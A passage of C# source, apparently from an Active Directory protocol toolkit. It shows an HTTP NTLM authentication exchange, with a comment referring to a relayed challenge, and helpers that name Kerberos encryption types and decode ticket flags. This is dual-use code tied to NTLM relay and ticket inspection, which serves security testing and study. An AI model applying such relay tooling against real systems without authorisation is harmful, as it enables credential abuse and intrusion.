    Dictionary<string, string> ReadResponse()
    {
        var headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        string ReadLine()
        {
            var sb = new System.Text.StringBuilder();
            int prev = -1;
            while (true)
            {
                int c = s.ReadByte();
                if (c < 0) return sb.ToString();
                if (prev == '\r' && c == '\n') { sb.Length -= 1; return sb.ToString(); }
                sb.Append((char)c);
                prev = c;
            }
        }

        ReadLine(); // status line
        while (true)
        {
            string line = ReadLine();
            if (line.Length == 0) break;
            int colon = line.IndexOf(':');
            if (colon > 0) headers[line[..colon].Trim()] = line[(colon + 1)..].Trim();
        }

        if (headers.TryGetValue("content-length", out string? cl) && int.TryParse(cl, out int len) && len > 0)
        {
            var body = new byte[len];
            int read = 0;
            while (read < len) { int n = s.Read(body, read, len - read); if (n <= 0) break; read += n; }
        }

        return headers;
    }

    Get(null);
    ReadResponse();                                            // 401 WWW-Authenticate: NTLM
    Get("NTLM " + Convert.ToBase64String(ntlm.CreateNegotiate()));
    Dictionary<string, string> challengeHeaders = ReadResponse(); // 401 with the relayed Type 2
    byte[] type2 = Convert.FromBase64String(challengeHeaders["WWW-Authenticate"].Substring(5).Trim());
    DotNetPacket.Protocols.Ntlm.NtlmAuthResult auth = ntlm.CreateAuthenticate(type2, domain, user, password);
    Get("NTLM " + Convert.ToBase64String(auth.Message));
    ReadResponse();                                            // 200 / 401
}

// --- ticket helpers (describe-ticket) -----------------------------------------------------------

// Kerberos encryption-type number -> name (RFC 3961/3962/4757 registry subset).
static string EtypeName(int etype) => etype switch
{
    1 => "des-cbc-crc",
    3 => "des-cbc-md5",
    16 => "des3-cbc-sha1",
    17 => "aes128-cts-hmac-sha1-96",
    18 => "aes256-cts-hmac-sha1-96",
    23 => "rc4-hmac",
    24 => "rc4-hmac-exp",
    _ => "unknown",
};

static string BytesToHex(byte[] b) => Convert.ToHexString(b).ToLowerInvariant();

// Decode the common RFC 4120 ticket-flag bits from the 4-byte big-endian flag word.
static string DescribeTicketFlags(byte[] flags)
{
    if (flags.Length < 4)
    {
        return "(none)";
    }

    uint v = ((uint)flags[0] << 24) | ((uint)flags[1] << 16) | ((uint)flags[2] << 8) | flags[3];
    var names = new List<string>();
    void Bit(int msbIndex, string name)
    {
        if ((v & (1u << (31 - msbIndex))) != 0)
        {
            names.Add(name);
        }
    }

    Bit(1, "forwardable");
    Bit(2, "forwarded");
    Bit(3, "proxiable");
    Bit(4, "proxy");
    Bit(5, "may-postdate");
    Bit(6, "postdated");
    Bit(8, "renewable");
    Bit(9, "initial");
    Bit(10, "pre-authent");
    Bit(11, "hw-authent");
    Bit(12, "transited-policy-checked");
    Bit(13, "ok-as-delegate");
    Bit(14, "enc-pa-rep");
    return names.Count == 0 ? "(none)" : string.Join(",", names);
}

// Top-level listing (no-arg / `help` / default-error path). The command catalogue,
// per-parameter detail, and examples all live in CommandHelp (single source of truth).
static void PrintUsage() => CommandHelp.PrintOverview();
